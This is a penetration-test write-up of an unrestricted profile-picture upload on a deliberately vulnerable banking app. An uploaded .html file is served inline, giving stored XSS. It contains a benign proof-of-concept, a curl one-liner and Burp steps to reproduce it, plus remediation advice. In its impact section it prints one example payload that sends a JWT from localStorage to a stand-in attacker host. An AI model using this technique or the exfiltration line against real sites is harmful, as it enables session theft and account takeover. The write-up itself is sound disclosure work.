# Day 08 — Unrestricted File Upload → Stored XSS

**Target:** `https://vulnbank.org` (hosted Commando-X/vuln-bank)
**Date:** 2026-12-13
**Class:** Unrestricted Upload — **CWE-434**, OWASP **A04:2021** · leads to Stored
XSS — **CWE-79**, OWASP **A03:2021**
**Tracker items:** #15 (unrestricted file upload / path traversal)

---

## Summary

The profile-picture upload (`POST /upload_profile_picture`) performs **no
server-side validation** of the file. Any extension and any content-type is
accepted — the only "images only" rule is the `accept="image/*"` attribute on the
HTML form, which is cosmetic.

Worse, uploaded files are served straight back from `/static/uploads/`, and an
**`.html` file is returned with `Content-Type: text/html` and
`Content-Disposition: inline`** — so it renders in the browser. Uploading an HTML
file with a script therefore gives **stored XSS** running in the `vulnbank.org`
origin.

I proved the script execution with a self-contained, benign payload (it only
renames its own browser tab). I did **not** weaponize it against tokens or other
users.

---

## Why this matters (plain terms)

A file upload should pin down three things: the **extension** (allow-list:
`.png/.jpg/...`), the **content** (check the real magic bytes, not the claimed
type), and **how it's served** (force a download / non-HTML content-type, or
serve from a separate domain). VulnBank does none of these. It takes the bytes,
keeps the attacker-chosen name, and hands them back from the app's own origin.
Once the server is willing to return your file as `text/html`, "upload a picture"
becomes "host a page on the bank's domain" — and any script on that page runs as
if the bank wrote it.

---

## Setup

Upload endpoint and field, read from the dashboard JS/HTML:

```js
fetch('/upload_profile_picture', { method:'POST', headers:{Authorization:'Bearer '+token}, body: formData })
```
```html
<input type="file" id="profile_picture" name="profile_picture" accept="image/*" ...>
```
Stored files are referenced on the dashboard as `/static/uploads/<name>`. All
testing below used accounts I registered myself.

---

## Finding A — No upload validation (item #15)

Four files, one authenticated account, all accepted with `HTTP 200`:

| File sent | Declared type | Upload | Served back as |
|---|---|---|---|
| `real.png` (PNG header) | image/png | 200 | `image/png` |
| `shell.php` (inert text) | image/png | 200 | `application/octet-stream` |
| `page.html` (inert HTML) | text/html | 200 | **`text/html; charset=utf-8`** |
| `text.png` (plain text) | image/png | 200 | `image/png` |

Observations:

- **Extension:** not checked — `.php` and `.html` are accepted.
- **Content-type:** not checked — `text.png` is plain text sent as `image/png`.
- **Magic bytes:** not checked — the server never inspects the actual content.
- **Served MIME is derived from the extension**, not the bytes (`text.png` →
  `image/png`; `page.html` → `text/html`).

The stored path is returned in the response:

```json
{ "file_path": "static/uploads/267327_page.html",
  "message": "Profile picture uploaded successfully", "status": "success" }
```
Names are `<6-digit-random>_<your original filename>`. The random prefix means
another person can't *guess* your URL, but the uploader is handed the exact URL
and can share it — which is all a delivered-link XSS needs.

## Finding B — Stored XSS via an uploaded `.html` (CWE-79)

Because `.html` comes back as `text/html; charset=utf-8` with
`Content-Disposition: inline`, the browser renders it. I uploaded:

```html
<h1>DAY8 upload XSS PoC (benign)</h1><script>document.title="DAY8-XSS-FIRED"</script>
```

Loading the returned URL `https://vulnbank.org/static/uploads/79178_xss.html`
executed the script — the browser tab title became **`DAY8-XSS-FIRED`**. The
script ran in the **`vulnbank.org` origin**.

**Why that origin matters:** Day-04 established the app stores its JWT in
`localStorage`. A script running on `vulnbank.org` can read `localStorage`, so a
weaponized upload (`<script>fetch('//attacker/?t='+localStorage.jwt_token)</script>`)
would exfiltrate the victim's token → **account takeover**. I deliberately did not
build that — the benign title-change is enough to prove code execution.

## Negative result — no PHP execution

`shell.php` was accepted and stored, but it is served as
`application/octet-stream` (downloaded, not run). This is a Python/Flask app with
no PHP engine, so `.php` upload does **not** give RCE here. Worth stating plainly:
the bug is unrestricted upload → **stored XSS**, not a web shell.

---

## Reproduce with the script

[`scripts/upload_probe.py`](scripts/upload_probe.py) registers an account, uploads
the four files above, and fetches each back to show how it's served:

```bash
python3 scripts/upload_probe.py --base https://vulnbank.org
```
```
file         upload   served as                   verdict
----------------------------------------------------------------------
real.png        200   image/png
shell.php       200   application/octet-stream
page.html       200   text/html; charset=utf-8    <-- served as HTML: stored-XSS vector
text.png        200   image/png

All four uploaded (HTTP 200): no extension, content-type, or magic-byte check.
The .html case is served back as text/html, so it renders in the browser.
```

### One-liner (no clone)

```bash
B=https://vulnbank.org; PW='Testpass123!'; U="up_$(openssl rand -hex 3)"; curl -s -X POST $B/register -H 'Content-Type: application/json' -d "{\"username\":\"$U\",\"password\":\"$PW\"}">/dev/null; TK=$(curl -s -X POST $B/login -H 'Content-Type: application/json' -d "{\"username\":\"$U\",\"password\":\"$PW\"}"|python3 -c "import sys,json;print(json.load(sys.stdin)['token'])"); printf '<h1>benign</h1><script>document.title="DAY8-XSS-FIRED"</script>' > /tmp/x.html; curl -s -X POST $B/upload_profile_picture -H "Authorization: Bearer $TK" -F 'profile_picture=@/tmp/x.html;type=text/html'
```
Open the returned `file_path` URL in a browser: the page renders and the tab
title becomes `DAY8-XSS-FIRED`, proving the uploaded script executed on the
bank's origin.

## Reproduce in Burp Suite

1. Upload any image through the dashboard and capture
   `POST /upload_profile_picture` (multipart) in **Proxy → HTTP history**.
2. *Send to Repeater.*
3. In the multipart body, change `filename="whatever.png"` to `filename="x.html"`
   and the part body to `<h1>hi</h1><script>document.title='pwned'</script>`.
   *Send* → `200` with a `static/uploads/..._x.html` path.
4. Open that URL in Burp's browser — it renders and the script runs.

---

## Impact & severity

| | |
|---|---|
| **Confidentiality** | Low → (realistically High) — script on the app origin can read the JWT in `localStorage` |
| **Integrity** | Low — act as the victim in the app once their token/session is used |
| **Availability** | None |
| **Privilege needed** | Low — any registered user can upload |
| **User interaction** | Required — victim opens the uploaded link |

**CVSS 3.1:** `AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N` → **5.4 (Medium)**

Base score is Medium, but the real-world ceiling is higher: because the token
lives in `localStorage` and the file is served same-origin, a weaponized upload
leads to **account takeover**. Scope is Changed — the injected script executes in
the context of any user who opens the link, not just the uploader.

---

## Fix

- **Allow-list extensions** (`.png/.jpg/.jpeg/.gif/.webp`) and verify the real
  **magic bytes** match; reject on mismatch.
- **Never serve uploads as `text/html`.** Force `Content-Type` to the validated
  image type (or `application/octet-stream` + `Content-Disposition: attachment`),
  and set `X-Content-Type-Options: nosniff`.
- Serve user uploads from a **separate, cookieless domain** so even a rendered
  file can't touch the app origin or its storage.
- Generate a random server-side filename and drop the user-supplied name
  entirely (also closes path-traversal via the filename).
- Move the JWT out of `localStorage` into an `HttpOnly` cookie (Day-04) so XSS
  can't read it.

---

## Notes / ROE

- All uploads were to accounts I registered. The XSS PoC only changed its **own**
  tab title and was opened by me, in my own browser — it never read a token,
  called out to any server, or targeted another user.
- **Path traversal** via the filename (e.g. `../../` to write outside
  `static/uploads/`) is listed in tracker #15 but was **not** attempted on the
  shared host: a traversal write could overwrite application files, which is
  destructive. That test is reserved for a local instance.
- Honest `User-Agent` sent on every request (`day08-upload-probe`); the host's
  Cloudflare returns `1010` to the default `urllib` agent, which is why the
  script sets one explicitly.
